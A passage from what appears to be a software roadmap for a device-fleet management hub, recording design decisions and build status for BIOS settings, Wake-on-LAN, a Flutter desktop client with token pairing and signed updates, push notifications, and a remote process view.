the same way `update_bios` gets its answer from the BIOS version after the flash rather
than from the command result.

**Two of the three open parameters are now resolved.**

- **`set_bios_settings` is NOT favoritable.** The tempting argument was that a boot-order
  policy is genuinely reusable across a fleet — but the command carries a change id
  belonging to one machine and one already-issued set of writes, so a saved copy would
  replay a resolved change against a machine whose attribute names may not even match (v1
  maps no vendor vocabulary, so a Dell's `WakeOnLan` means nothing on a Lenovo). The
  reusable thing is a *named set of attribute values*, which is a different object from a
  command and belongs with the alias layer if that is ever built. `refresh_bios_inventory`
  stays favoritable.
- **A pending change lives in its own `bios_changes` table**, not per attribute on
  `machine_bios` and not on the command result — see the reasoning in the built entry
  above. The deciding factor was that the next heartbeat overwrites the inventory blob
  wholesale and would take per-attribute markers with it.

**Nothing left to decide.** The last open parameter — whether firmware payloads reuse
`packages.py`'s blob store — resolved to "its primitives, not its root"; see the built
entry above for why sharing a root would eventually have one feature deleting the other's
bytes. What remains is a **signed agent release** (build + `sign_release.py --sign-agent`
+ asset upload) before the fleet gains any of #9, and the first-contact WMI findings that
only real Dell/HP/Lenovo hardware can produce.

---

## ✅ 10. Wake-on-LAN   ·   hub 1.63.0 + agent 3.21.0

Built. `wake.py` (model, flask-free) + `wake_web.py` (console API), a `machine_nics` /
`machine_network` / `wake_requests` schema, a **Network tab** on the machine page, a
fleet-wide wake on the Asset Inventory page, `wake.*` settings, and two new command types —
`wake_machine` (issued to a *peer*) and `prepare_wake` (the precondition remedy). Agent
half: `Network/NicReader.cs`, `NetworkInventoryReporter.cs`, `WakeMachineExecutor.cs`,
`PrepareWakeExecutor.cs`. **The agent half shipped in agent 3.21.0.**

Delivered as specified below. **All four open parameters resolved:**

- **`wake_machine` is NOT favoritable.** It is the only command type in the product whose
  target machine is not the machine it is about: the params carry somebody *else's* MAC and
  broadcast address, resolved when the scheduler picked that relay. A saved copy replayed
  against a different machine would broadcast a MAC onto a subnet it is not on — a packet
  that goes nowhere, reported as sent. **`prepare_wake` IS favoritable**, and is the one
  that wanted to be: it carries no machine-specific payload at all, and "make these twelve
  PCs wakeable" is exactly the shape a favorite is for. Most of a WoL rollout is
  preconditions, so the fleet-wide verb is the one that matters.
- **The hub's own broadcast: yes, as a fallback only** (`wake.hub_broadcast`, on by
  default). Taken only when no awake peer exists AND the hub can prove it shares the
  target's subnet — which it decides from the **routing table**, not by enumerating
  interfaces: connecting a UDP socket sends nothing and answers "which local address would
  I source from to reach that host", and if that address is inside the target's subnet the
  hub is on that segment. Pure stdlib, no platform-specific interface API. This closes the
  real hole in peer-relay — 3am, every PC on the subnet asleep — for a single-site fleet,
  without becoming the mechanism the design rejected.
- **How long before a wake is reported unsuccessful: two different clocks, because there
  are two different silences.** `wake.request_ttl_seconds` (15 min) bounds how long to keep
  *looking for a relay* before the outcome is `no_relay`; `wake.confirm_timeout_seconds`
  (5 min) bounds how long to wait for the *target's own check-in* after the packet went out
  before the outcome is `no_answer`. Collapsing them into one number would have made a
  machine on an all-asleep subnet indistinguishable from one that was sent a packet and
  never came back, which are the two situations an operator most needs told apart.
- **A wake request DOES persist across ticks**, exactly like a backup request — that is
  what makes a target on an all-asleep subnet get woken by the first peer to come online,
  within one tick of it arriving. Bounded by the TTL above, because a wake asked for on
  Friday evening must not fire on Monday morning when the first person to arrive supplies
  the peer it was waiting for.

**Three implementation-level decisions worth carrying forward:**

- **Confirmation compares against `sent_at`, not against online-ness.** A machine can read
  online on a `last_seen` from eighty seconds BEFORE the packet went out, so a boolean
  "is it up now" would confirm a wake nobody performed — every time, for any machine merely
  flapping in and out of the 90-second offline window. `backup_machine_roster()` therefore
  grew a `last_seen` field, and only a check-in newer than the packet counts. This is the
  single sharpest edge in the feature: it fails in the direction of looking like it worked.
- **A malformed `network` report replaces nothing.** The adapter set is REPLACED on each
  report (a dock unplugged must disappear, because a stale adapter is a stale *subnet* and
  the hub would go on offering that machine as a relay for a segment it left) — and
  replace-semantics plus a lenient parse is how a truncated body silently empties a good
  inventory and leaves a machine unwakeable with nothing on screen to say why. So an absent
  or non-list `nics`, and a non-empty list in which nothing parsed, are both refused; an
  **empty list** is a real claim and is honoured. Found by the tests, not by reasoning.
- **The relay's answer comes from the command row, not a new agent endpoint.** `firmware`
  needed one; this does not. The relay's whole job is one `sendto`, its answer is a success
  bit, and the command queue already carries success bits with an audit trail — a second
  endpoint would be a second thing to authorise for no extra information. A failed or
  expired relay command puts the request back to `pending` with that peer excluded, rather
  than failing it: one agent being unable to send is not evidence the target cannot be
  woken, and there may be nine other machines on that subnet.

**The scheduled pairing is wired through the schedulers that already exist**, which is the
reuse this entry asked for. `packages.pending_target_machines()` and
`firmware.pending_target_machines()` are READS that answer "which machines is this window
waiting on"; `app.wake_pending_targets()` wakes the offline ones, opt-in via
`wake.auto_wake_targets` (off by default — waking a fleet at 3am is a decision, not a side
effect of scheduling a deploy). No third window/target/status machine was built: a wake is
a *precondition* of a window, not a job kind with windows of its own.

**The preconditions are inventory, and they have a remedy.** `wake.diagnose()` names every
reason a machine cannot be woken — `no_report`, `no_wired_nic`, `wireless_only`,
`no_address`, `wake_disabled`, `fast_startup` — as codes the console translates, so a
machine that can never be woken says so instead of being offered a button that silently
does nothing. `prepare_wake` is the other half: it ticks the device's own "allow this
device to wake the computer" (via `powercfg /deviceenablewake`, the supported path), sets
the driver's `*WakeOnMagicPacket` advanced property, and turns Fast Startup off. **Both NIC
settings have to be on**: an adapter allowed to wake the machine but with magic-packet wake
turned off in its driver looks perfectly configured in Device Manager and ignores every
packet. Wireless adapters are never touched — this mechanism cannot wake a laptop over
Wi-Fi, so enabling wake there would change a machine's power behaviour and battery life for
no benefit at all.

**Not covered by tests, and worth saying:** everything above is exercised against literal
payloads and a fake roster, with no network. What that cannot cover is `NicReader.Read()`
against real hardware — the WMI device power policy, the `*WakeOnMagicPacket` value a given
driver actually publishes, whether a docked laptop reports the dock's adapter, and whether
`powercfg /deviceenablewake` matches on the description this reader reports. Expect the same
shape of finding the LDAP and TURN work produced on first contact.

<details>
<summary>Original spec</summary>

Power a sleeping machine on from the console, so an out-of-hours patch window or a remote
session does not depend on someone being at the desk to press a button. Small feature,
one real design decision.

**Prerequisite: a NIC inventory the hub does not have.** Nothing in the product collects
a MAC address or an IP address today — `machine_info` has no network columns at all. So
this starts with a new agent-side reporter on the `BackupProfileReporter.cs` change-only
pattern, sending per wired adapter: MAC, IPv4, prefix length and link state, into a new
`machine_nics` table. A table rather than columns because a machine has several adapters
and which one is the wake target changes with a dock. Rides the heartbeat under a
`network` key with the same never-fatal handling as `profiles` and `remote`.

**Delivery is agent peer-relay.** The hub picks an **online** machine whose reported
IPv4/prefix puts it on the same subnet as the target and issues *it* a new `wake_machine`
command carrying the target MAC and broadcast address; that agent sends the magic packet
to UDP 9. This is the only mechanism that works across sites and VLANs without touching
router configuration — a hub-sent broadcast reaches the hub's own L2 segment and nothing
else, which for a multi-site helpdesk is the wrong default.

- **Subnet grouping is the design**, so it is worth saying explicitly: the group key is
  `(ipv4 & mask, prefix)` computed hub-side from the reported NICs — never inferred from
  the source address of the last heartbeat, which is the NAT'd edge address and would
  group an entire site into one fictional subnet.
- **"No relay available" is a first-class, named outcome, not a failure.** Every machine
  on a subnet being asleep is the *expected* state at 3am. "No awake machine on
  10.4.7.0/24 to relay through" is a diagnosis someone can act on; "wake failed" is not.
- **The result is a wake *attempt*, and the console has to say so.** WoL is
  fire-and-forget — nothing acknowledges a magic packet, and a machine that was already
  awake looks identical to one that just woke. The honest shape is
  optimistic-then-confirmed: the command succeeds when the packet is sent, and the
  machine's own next heartbeat is what turns the row green. Same indirection as "Back up
  now", where recording a request and reporting it truthfully beat pretending to talk to
  a machine that cannot answer.
- **Fleet-wide and scheduled waking**, so a maintenance window can wake its targets before
  the deploy scheduler dispatches into a dark office — that pairing, not the manual
  button, is what makes this worth building. Reuse the existing deployment scheduler
  rather than adding a second one.
- **Gate**: `issue_commands` plus machine scope, like `restart` and `shutdown`. No new
  capability — waking a PC is strictly less dangerous than shutting one down, and the
  vocabulary is already large.

**Constraints — most of a WoL rollout is preconditions, not code**: the firmware wake
setting (**that is #9's job**, and the reason these two arrived together); the NIC
driver's own "Allow this device to wake the computer" power setting, which the agent can
set locally; **Windows Fast Startup**, which turns shutdown into a hybrid state that
defeats wake-from-S5 on many machines; and Wi-Fi, over which this mechanism cannot wake a
laptop at all. A machine that can never be woken should be shown as such from its
inventory rather than offered a button that silently does nothing.

**Still to decide during implementation**: whether `wake_machine` is favoritable; whether
the hub should *also* try its own broadcast when it happens to share the target's subnet
(rejected as the primary mechanism, cheap as an addition); how long to wait before
reporting a wake as unsuccessful; and whether a wake request persists across ticks like a
backup request does, so a target on an all-asleep subnet is woken by the first peer that
comes online.

*(All four were resolved as described above.)*

</details>

---

## 🚧 11. Desktop & mobile app   ·   hub 1.69.0 + 1.119.0   ·   client 1.1.0

**The hub half is built (1.69.0), 1.0.0 is published on stable, and 1.1.0 is signed and
published on the BETA channel** (roadmap #21) — one version sequence, so promoting it is
copying `hub/client.manifest.beta.json` over the stable one, not renumbering anything.
Beta first because of the paragraph below: the client has never been run against a live
hub, and the operators who can say whether pairing works are the ones who opt in.
It analyzes clean and its 48 tests pass. The Windows binary now exists, and the app has
been **launched**: the window opens, every plugin DLL resolves, and `local_notifier`
registers the Start Menu shortcut that gives an unsigned non-MSIX build the application
identity Windows demands before it will show a toast at all.

**What remains unverified is the client against a live hub.** Launching it proves the
packaging; it exercises neither pairing, nor the ten-second poll, nor a single hub
endpoint, because those need a reachable hub and an OAuth round trip. The "first contact
with hardware" finding this entry predicts is therefore still ahead of it, not behind.

Running the tests immediately earned its keep. It found a **real race in the pairing
flow**: the loopback listener was attached AFTER the browser was opened, so a browser
already running and signed in could complete the round trip before anything was listening,
and the pairing would hang until its five-minute timeout with nothing to say why. The
listener is now attached first.

A second bug surfaced the same way, and is worth recording because **a passing test was
hiding it**. `AlertNotifier.reset()` — documented as "used by the tests, and by sign out" —
was called by the tests and by nothing else. The notifier is built by a Provider with no
dependencies, so one instance serves the whole process and outlives every pairing: after a
sign-out and re-pair, the next operator started against the previous one's seen-set with
priming already spent, and their first poll toasted every alert that operator had not seen.
Two people sharing a helpdesk PC rarely share a machine scope, so that is not a short list
— it is precisely the launch-notification storm `_priming` exists to prevent, arriving at
sign-in instead of at startup. `reset()` now happens in `SessionController.forget()`, the
one seam both the sign-out button and a poll killed by a 401 pass through.

**The transferable part is why the test passed.** `notify_test.dart` asserted that
`reset()` returns the notifier to priming, and it did — the unit was correct and the seam
to it was missing, which is not something a test that constructs the class directly can
see. Two changes close that: `notifyNew` now returns the alerts it raised, because a toast
is invisible under a test binding and `isPriming` was the only observable, and a flag
cannot distinguish "raised nothing" from "raised nine"; and `test/session_test.dart` drives
the real providers, so the WIRING is pinned rather than the unit. Both new tests fail
against the old code, one of them reporting the two toasts an operator would have seen.

The console is a good web app, but it is a *web* app: watching a fleet means keeping a tab
open, and an alert raised at 02:00 by a rule reaches nobody until someone looks at the
Alerts tab. This adds a **native client** — Flutter, one
codebase, **Windows desktop in v1**, Android/iOS as an addition rather than a rewrite.

v1 scope is the fleet list, machine detail, alerts with OS notifications, Wake-on-LAN and
saved commands as quick actions. The open parameters were resolved as:

- **Flutter, not React Native + Electron.** RN's desktop story would have meant Electron as
  a *second* shell — two runtimes, two build systems, and a desktop half that is Chromium
  anyway, at which point a PWA was cheaper. Flutter covers Windows, Android and iOS from
  one codebase with `flutter_webrtc`/`xterm.dart` waiting for the tiers after v1. The cost
  is honest and paid once: Dart is new to this project, and `app/` is its first real build
  toolchain.
- **The hub gained authentication and a download, and no new data endpoints.** Every v1
  screen is composed from routes that already existed, are already scope-filtered and are
  already tested — `/api/machines`, `/api/alerts`, `/api/wake/*`, `/api/fleet/favorites`,
  `/api/fleet/commands`. A screen needing data the console does not serve is a screen
  outside v1, not a reason for a route.
- **No Socket.IO in the app.** It is `transports=["polling"]`, CORS-pinned to `HUB_URL`,
  and costs a waitress thread per open connection. A native client would have forced that
  origin list open — the exact thing app.py's own comments warn against with cookie auth.
  The app polls `/api/machines` every 10 s, which is what the Inventory page already does
  at 30 s. Live temperature is not worth reopening CORS for.
- **Push is phase 2, and v1 needs none.** A running desktop app holds its own connection
  and raises its own toasts from the alert delta; an app that is not running has nothing to
  notify. Building an FCM sender now would mean shipping untested plumbing against no
  client. The `api_tokens` table carries nullable `push_kind`/`push_token` columns so the
  phone build lands on the device registry that already exists rather than a second one
  that could disagree about which devices there are.
- **English only in v1, catalogs bundled and runtime-switchable in v2.** No string is
  written inline (`app/lib/strings.dart`), which is the whole v1 cost and what makes v2 an
  asset drop instead of a sweep through every screen. v2 bundles rather than fetches: this
  app gets opened in a car park on a phone with no signal, and labels that depend on a
  round-trip are labels that are sometimes blank.

### Built (hub side) — device tokens

`apitokens.py` (model, flask-free) + `apitokens_web.py` (pairing, device administration,
the download page), `clientrelease.py` (the signed client catalogue), a Devices tab on the
Users page, a Download Client page, and `--sign-client` in `sign_release.py`.

**Authentication is a second way through the one existing gate.** `login_required` is the
single seam every console route passes through and is injected into every blueprint, so
one change covers the whole surface: a `Bearer tmu_<token_id>:<secret>` header resolves to
a device identity, and the session path is untouched. Three properties carry the security
of adding a months-long credential on somebody's laptop to a hub whose entire perimeter has
been `ALLOWED_EMAILS` + a session since command signing was removed:

- **A token is a CEILING, intersected LIVE.** The capability subset is chosen at pairing;
  the effective set is `token ∩ owner's real capabilities`, recomputed per request in
  `permissions_web._narrow_to_device`. Without the intersection a token minted while
  someone was an admin keeps admin after they are demoted — the credential outliving the
  grant is exactly the failure a bearer token introduces and a session does not.
  `login_allowed` is re-run per request too, so removing somebody from every group kills
  their paired devices immediately rather than at expiry.
- **`manage_settings`, `manage_users`, `manage_permission_groups` and `manage_firmware`
  are refused at MINT time.** Console administration stays in the console, and the cheapest
  way to guarantee a laptop in a bag cannot rewrite the permission model is for the
  credential to have never been able to. Even a break-glass superuser is refused.
- **Tokens expire and the expiry slides on use**, against each row's OWN `lifetime_days`
  rather than the current fleet default — the same rule `packages.py` applies to retry
  policy, so raising `hub.device_token_lifetime_days` never silently extends a device
  somebody agreed to a shorter lifetime for.

**Pairing: RFC 8252's native-app flow, because there is no password and there must not be
one.** The app binds a loopback listener, opens the SYSTEM browser at `/app/pair`, the hub
authenticates it through the existing OAuth path (`_complete_login` untouched), an operator
confirms the device and its capabilities on a consent page, and a one-time code comes back
to loopback and is exchanged once.

- **Nothing is minted until the code is exchanged.** The consent page records a GRANT; the
  token does not exist until the device collects it, so an abandoned pairing leaves no
  credential and no plaintext token is ever at rest, not even for the sixty seconds the
  code lives. Single-use is a conditional DELETE, so a race has exactly one winner, and an
  expired code is CONSUMED rather than left for a second attempt.
- **The redirect is validated as literal loopback only** — `127.0.0.0/8` or `::1`, an
  unprivileged port, no fragment, no credentials, no `localhost`. This is the sharpest edge
  in the feature: the redirect carries a code that becomes a fleet credential and arrives
  in a query string, so an open redirect here mails somebody's console access to whoever
  crafted the link. `localhost` is refused deliberately even though it usually resolves
  correctly — it is a NAME, resolved through a hosts file the hub cannot vouch for — and the
  refusal names the fix rather than being silent about it.
- **A copy-paste code is the fallback**, built now rather than retrofitted, because it is
  also the path a phone takes through a custom URL scheme in phase 2.

**Two implementation-level notes worth carrying forward:**

- **A device token must never become a session.** The identity is stashed on `flask.g`, not
  in `session`, because writing it into the session would make Flask return a signed
  session cookie — and that cookie would carry no capability ceiling. A token that can be
  laundered into something stronger than itself is not a ceiling at all.
- **The CSRF content-type rule does not apply to bearer callers, and that is the rule
  rather than an exception to it.** app.py's own note already says CSRF rides an AMBIENT
  credential; a bearer header is not ambient, which is why `/api/agent/*` is correctly
  outside the check. `tests/test_csrf.py` pins both halves together, so a change that
  relaxed the cookie path while "keeping" the token path fails.
- **`tmu_` is an authentication boundary, not a naming convenience.** Agent auth is
  `Bearer <agent_id>:<token>`, parsed by five copies of `_bearer_agent`. The prefix makes
  "agent token at a console endpoint" and "user token at an agent endpoint" parse failures
  at the door rather than lookups that happen to miss. Both directions are tested.

**Also cleaned up here** (found while wiring this up): ten blueprints each spelled out
`(session.get("user") or {}).get("email", "unknown")` for the audit actor. They now all
call `permissions_web.current_actor()`, so an action taken from the app is attributed to
the operator who paired it instead of being recorded as `unknown` — one implementation of
"who is this caller", for the same reason `login_required` and `access` are passed around
rather than re-declared.

### Built (hub side) — the Download Client page

A first-class console page that renders **whatever the signed manifest lists**, never a
hand-maintained list of links: a hardcoded page is one that offers an Android build three
weeks before the APK exists and keeps offering one that was pulled. Adding a platform is a
release action — build, re-sign, push — with no hub change and no console change.

- **The manifest holds a LIST of builds.** The agent's is `{version, sha256, url}` because
  it has one artifact; a client has several and will have more, so this is
  `{version, builds: [{platform, arch, kind, filename, size, sha256, url}, …]}`, signed as
  one document with the **same Ed25519 key that signs the agent**. One trust root for every
  artifact this project ships, because a second signing key is a second private key to keep
  safe.
- **The signature is verified before the page renders**, not before the download. The
  console is somewhere operators already trust; an unverified page there would let anyone
  who could write a file into the hub's code directory hand the whole helpdesk a binary.
  Failure is a 503 carrying the reason — "no client has been published yet" and "this
  manifest is not signed by your release key" are different situations, and an empty list
  would render them identically.
- **iOS is a `link` kind, not a file.** Apple does not permit installing an app from a
  link to a file, so the distinction exists from the start rather than arriving later as a
  special case in the template.
- **The manifest ships under `hub/`, not under `app/`** — load-bearing, and the reason it
  is called out. The hub's self-updater mirrors the `hub/` directory and nothing else, so a
  manifest beside the Flutter sources would never arrive on an installed hub: the identical
  shape of the 1.27.x bug where `packages.py` was left out of the runtime file list and the
  hub died on import. `/download/manifest.json` and its `.sig` are served unauthenticated
  as the EXACT bytes on disk, because an installed client needs them to check for its own
  update before it has been paired with anything, and re-serialising them would break the
  detached signature.

### Built (client side) — the update check and the release script

**The client verifies the same signed manifest before offering an update**, with the same
embedded public key the agent's `SelfUpdater` uses. Checked once per launch, after the
device is paired. Both `/download/manifest.json` and its `.sig` are unauthenticated on the
hub deliberately, so this works before a device has been paired and keeps working after its
token is revoked — an app that could not tell you it was out of date until you signed in
would be least useful exactly when it was most stale.

- **It asks; it never installs.** The agent self-updates because it runs unattended as
  SYSTEM. This app has a person in front of it, so the dialog names the version, shows the
  sha256 the download page publishes, and opens the signed URL in a browser — where the
  operator can see what they are downloading and their own AV will look at it. That
  resolves the open parameter this entry left ("self-update, or just report?").
- **"Skip this version" is per VERSION, not forever.** Without it an operator who cannot
  install software today sees the same dialog every launch and learns to dismiss it unread
  — and the one they eventually dismiss unread is the one carrying a security fix.
- **A release with no build for this machine is not an update.** An Android-only release
  must not send a Windows operator to a page with nothing on it for them.
- **Every refusal is tested against REAL Ed25519**, with an ephemeral keypair rather than a
  stubbed verifier: unsigned, signed-by-another-key, and edited-after-signing all have to
  produce "not an update", and a verifier tested against a fake verifier tests nothing.

**`release_client.py` is the client's equivalent of `--sign-agent`**, and it refuses rather
than warns. It runs `pub get` / `analyze` / `test` / `build` / package / sign, stopping on
a failing analyzer or a red test: a release script that ships a red build is worse than
none, because it looks like a process.

**It ASKS which version to publish**, rather than inferring it from whatever was left in
the tree. That is the decision most easily got wrong by muscle memory, and its failure is
silent: publishing a version that is not strictly newer than the last one means no
installed client ever compares it as an update, and nobody finds out. So the prompt names
what is currently published, offers the patch/minor/major bumps, warns when the answer is
not newer, and makes the *bump* the blank-Enter default rather than "keep". Choosing a new
version rewrites `app/lib/version.dart` and `pubspec.yaml` before the build, because that
constant is compiled into the binary and is what the update check compares against.
`--version` and `--keep-version` are the non-interactive answers.

**`sys.stdin.isatty()` is checked but not trusted**, and that is worth recording: under
MSYS/Git Bash it returns True even with stdin redirected from `/dev/null`, so a tty check
alone would hang a CI runner on a prompt nobody can see. `EOFError` is the real guard, and
the safe answer to it is "publish what is in the tree" rather than a guessed bump.

### Built (client side) — one instance per session (1.1.0)

**Launching the exe twice used to give the operator two of everything.** The window's X
hides to the tray rather than closing, so "running but invisible" is this app's ordinary
resting state, and double-clicking the exe again is the ordinary way back to it — not an
edge case. Two windows would have been cosmetic. **The cost that mattered was a second
alert poller**: each instance keeps its own delta seen-set, so every new alert toasted
twice, which is exactly the "operator learns to dismiss FleetHub notifications unread"
failure the priming and reset rules above were built to prevent.

A second launch now takes a named mutex, finds it held, wakes the running instance and
exits 0; the running instance un-hides, un-minimises and takes the foreground. Three
decisions inside that:

- **The guard is in the C++ runner (`windows/runner/single_instance.cpp`), not in Dart.**
  A Dart check runs after the engine has booted and the window exists, so the losing
  instance would flash a window before vanishing. In `wWinMain` it is invisible.
- **The mutex is session-scoped, not machine-wide.** Two operators on one box over RDP each
  get a client, each signed in as themselves with their own device token. A machine-wide
  mutex would have handed the first one an app and the second one a process that exits
  without explanation — the wrong answer for a helpdesk group.
- **The wake-up is a broadcast registered message.** It reaches hidden top-level windows,
  which is the state the running instance is usually in, and it avoids identifying the
  other process by window class — the runner's is the stock `FLUTTER_RUNNER_WIN32_WINDOW`
  that every Flutter app on the machine shares. What a broadcast cannot do is carry data,
  so the phase-2 `fleethub://` URL scheme will need a window lookup to forward the second
  launch's command line.

**This forced a change to how the generated runner is stored.** `app/windows/` was ignored
wholesale so a Flutter SDK upgrade would not arrive as a thousand-line diff. The guard
cannot live in `lib/`, and neither can the exe's `VERSIONINFO` block — which was still
Flutter's `com.example` boilerplate, and now names a real publisher and the GPL. Five files
under `windows/runner/` are therefore tracked, and everything else there stays generated.
`flutter create` overwrites those five with boilerplate, which is a **silent** failure — the
build stays green and the client just quietly opens second copies again — so
`release_client.py` checks all five before packaging and **refuses the release** rather than
warning, the same shape as its existing version-agreement check.

### Not yet done

- **The client has never talked to a hub.** It builds and it launches, but pairing, the
  poll loop and every endpoint behind them have only ever run against tests and fakes.
  This is now the one thing gating everything else here, including the Android port below.
- **Packaging is a zip, not an installer.** An unsigned installer is a SmartScreen warning;
  an unsigned zip is a folder. Revisit as MSIX once there is a code-signing certificate,
  which is also what would let toasts stop depending on `local_notifier`'s Start Menu
  shortcut for an application identity.
- **Phase 2**: the Android/iOS builds and the bundled localization described above. The
  hub half of push now exists (hub 1.119.0, below); what remains is the Android project
  itself, which is where the FCM plugin and the two localization keys live.

### Built (hub side) — push, phase 2's prerequisite   ·   hub 1.119.0

**The gap named below is closed on the hub side.** `push.py` (model, flask-free) +
`push_web.py` (three device-only routes), a `push` transport in `notify.py`, and
`FleetApi`'s four calls in the Flutter client. The `push_kind` / `push_token` columns that
have sat unused on `api_tokens` since the pairing work are now written by something.

**The delta is computed by a scan, not signalled from the alert raise path**, and that is
the decision the rest follows from. A callback would have had to live in
`alerts.upsert_rule`, which cannot today tell a NEW episode from the refresh of a running
one -- so a rule matched for a week would push on every evaluation tick, which is the
notification storm the client's `_priming` exists to prevent, arriving at 02:00 every ten
seconds. Instead each device carries a cursor and the scan works out what it has not been
told about, which is the same shape as the client's own seen-set: the phone and the desktop
agree about what "new" means rather than holding two definitions that drift.

- **Priming, at registration.** A phone paired on a Monday is told about nothing that
  already existed. The alternative -- deliver the open-alert backlog -- is what teaches
  somebody to swipe FleetHub notifications away unread, and the one they eventually swipe
  away unread is the one that mattered.
- **Delivery is not readership.** The cursor moves forward only when the app says the list
  was opened (`/api/push/seen`). Advancing it on delivery instead is how the fourth alert
  of the night arrives announcing "1" -- the count being wrong at exactly the moment the
  count is the whole message.
- **Scope is intersected LIVE, exactly as `permissions_web._narrow_to_device` does it.**
  This path runs with no request to read permissions off, so the intersection had to be
  rebuilt here rather than inherited. Without it, a device paired while its owner was an
  admin would go on being told about machines its own API calls now refuse to show it --
  the credential outliving the grant, in the one place nobody would think to look. Tested
  by demoting the owner AFTER pairing, which is the sequence that would otherwise pass.
- **The payload carries a COUNT and no content.** Not the machine, not the rule, not a
  temperature. Two reasons that agree: a push transits Google's servers and a helpdesk's
  machine names are the inventory of somebody's estate; and a notification is a nudge to
  open the app, where the list is already scoped and already correct.
- **The words come from the DEVICE, via `title_loc_key` / `body_loc_key`.** FCM and APNs
  both resolve a localization key against the app's own bundled catalog, which is a better
  fit than rendering here even setting aside the hub not knowing the phone's language: this
  entry chose bundled catalogs over fetched ones because the app gets opened in a car park
  with no signal, and a hub-rendered body would be the one string left depending on a round
  trip. `push_title` and `push_alerts` are therefore a compatibility API in the same sense
  as the `MIN_*_AGENT` constants -- rename one and every phone shows its raw key.
- **Delivery rides notify.py's outbox rather than a second queue.** Durability across a
  restart, backoff, and not blocking the thread that noticed are all things that module
  already does. A 404 or 403 from FCM is treated as PERMANENT and clears the registration:
  it means the app was uninstalled, and retrying it five times per alert for a phone that
  no longer exists fills the outbox with noise that hides the failures worth reading.
- **APNs is refused, not omitted.** `apns` is a valid registration kind so the registry is
  right the day an iOS build exists, but the transport raises with the reason. APNs is
  HTTP/2 and `requests` is not, so building it means a second HTTP client in the hub's
  requirements -- for a platform needing an Apple Developer account this project does not
  have, against a build that has never been produced. It would be an untested dependency by
  the time anyone could use it.
- **`google-auth` was rejected** for the same shape of reason. The service-account
  assertion is thirty lines of RS256 against `cryptography`, which backups.py already
  depends on; the library brings a transport stack, a credentials-discovery chain and an
  async half, and this hub's dependency list is read by whoever has to approve an install
  on a helpdesk's server.
- **Credentials go in .env** (`FCM_SERVICE_ACCOUNT`, a PATH to the JSON key file), never
  the settings table -- the same rule that keeps SMTP credentials and the BIOS setup
  password out of a database that is inside the nightly backup.

**What this does NOT include, and deliberately:** there is no console indicator of which
devices are registered. The Devices tab still shows what it showed. That is a Tailwind
rebuild plus a locale sweep for a column nobody needs until a phone exists to appear in it,
and `/api/push/status` already tells the app both halves of the answer -- whether the hub
has credentials, and whether this install registered.

**Untested against anything real**, and the honest boundary is the same one the rest of
this entry draws: `scan`, the scoping, the priming and the message shape are covered by
`tests/test_push.py` (46 checks) and `tests/test_push_web.py` (25), but no push has ever
reached a phone, because that needs a Firebase project, an Android build and a device. The
first-contact-with-hardware finding this entry keeps predicting is still ahead of it.

### Phase 2 — what an Android build actually costs

Scoped rather than assumed, because "it's Flutter, so it's the same code" is true enough to
be misleading. Most of it IS the same code; the part that is not is precisely the part that
makes the current build a *desktop* app.

**Shared verbatim** — `models.dart`, `state.dart`, `api/`, `auth/pairing.dart`,
`auth/token_store.dart`, `update/updater.dart`, `strings.dart`, and every screen (fleet,
alerts, wake, commands, settings, the update prompt). That is the bulk of the client, and
it is the whole reason Flutter was chosen over React Native + Electron.

**Needs an Android counterpart** — checked against the resolved packages, not assumed:

| Plugin | Ships native code for |
|---|---|
| `window_manager` | windows, macos, linux — **no android** |
| `tray_manager` | windows, macos, linux — **no android** |
| `local_notifier` | windows, macos, linux — **no android** |
| `flutter_secure_storage` | android, ios ✅ |
| `shared_preferences`, `url_launcher` | federated, android ✅ |

1. **`main.dart` needs a platform branch.** Window sizing, the tray icon and close-to-tray
   are three desktop-only plugins, and a phone has no tray. The whole startup path splits.
2. **`notify.dart` needs a second implementation.** `flutter_local_notifications`, a
   notification channel, and the `POST_NOTIFICATIONS` runtime permission on API 33+. The
   alert-delta logic above it is unchanged and already tested.
3. **`NavigationRail` is a desktop shape.** A phone wants a bottom `NavigationBar`.
4. **Pairing works as-is but is not idiomatic.** The loopback listener functions on Android
   (the device's own browser can reach `127.0.0.1`), and the copy-paste code path is
   already built. An app link or custom URL scheme is the shape a phone should use, and the
   hub's pairing flow needs no change for either — which is why the fallback was built now
   rather than retrofitted.
5. **Release: `flutter build apk`, plus an Android signing keystore** (separate from, and
   unrelated to, the Ed25519 release key). The manifest's `builds[]` list already accepts a
   second entry with no hub change and no console change — exactly what it was made a list
   for — so `release_client.py` gains an android branch and nothing else does.

**The gap that decides whether this is worth doing: background alerts.** On Windows the app
sits in the tray and polls, so an alert raised at 02:00 reaches an operator with the window
shut. **Android kills background polling.** Without FCM an Android build shows alerts only
while it is open on screen, which removes most of the reason to want it on a phone — so the
push work is not a later refinement of the Android build, it is a prerequisite for it being
useful. That work is: a Firebase project, a hub-side sender against the `push_kind` /
`push_token` columns already on `api_tokens`, device registration over the existing device
token, and **content-free payloads** ("3 alerts", tap to open) so no machine name or
temperature transits Google. iOS is the same shape with APNs, plus an Apple Developer
account, and would appear on the Download page as a `link`-kind build rather than a file.

**Everything in that sentence except the Firebase project now exists** -- see the hub 1.119.0
section above, which also records why APNs is a refusal rather than a gap. What is left on
the app side is the Android project itself: the FCM plugin that produces a registration
token, the two calls to `/api/push/register` and `/api/push/seen` (already written, as
`FleetApi.registerPush` and `FleetApi.pushSeen`), and `push_title` / `push_alerts` in the
Android string resources, without which every notification displays its own key.

**Build prerequisites**, none of which are on the current build machine: the Android SDK
and a JDK (`flutter doctor` currently reports "Unable to locate Android SDK"), plus the
keystore above for a release APK.

**Recommended order: not before the Windows client has actually run.** Porting a client
whose desktop half has never been launched against a real hub risks finding the same bug
twice, in two places.

---

## ✅ 12. Processes on the machine Overview   ·   hub 1.71.0 + agent 3.24.0

A task manager for a machine you are not sitting at. The Overview tab grows a **Processes**
card: every process grouped by name with its CPU, memory, owner and PID, expandable to the
individual instances, and **End task** / **Restart** on the right-click menu. It answers the
call that starts "this PC has been at 100% since lunch" without opening a SYSTEM shell to run
`Get-Process` and read the output back to somebody.

**Actions are on a context menu, not in a column.** Task Manager's shape, and for Task
Manager's reason: a table of a few hundred rows is scanned, and two buttons on every one of
them widen the row, pull the eye off the numbers the card exists to show, and are no easier
to hit than a right-click on the one row that matters. The menu is also where the two actions
can differ per row — a critical process cannot be ended, a group of twelve cannot be
restarted as one — without the table growing a column of greyed-out buttons. The rows are one
roving tab stop with arrow-key movement, so Enter and the Menu key open the same menu; with
the buttons gone that is the only keyboard path to an action, which makes it load-bearing
rather than polish.

**Reading the list is `view`; ending or restarting is `issue_commands`.** No new capability
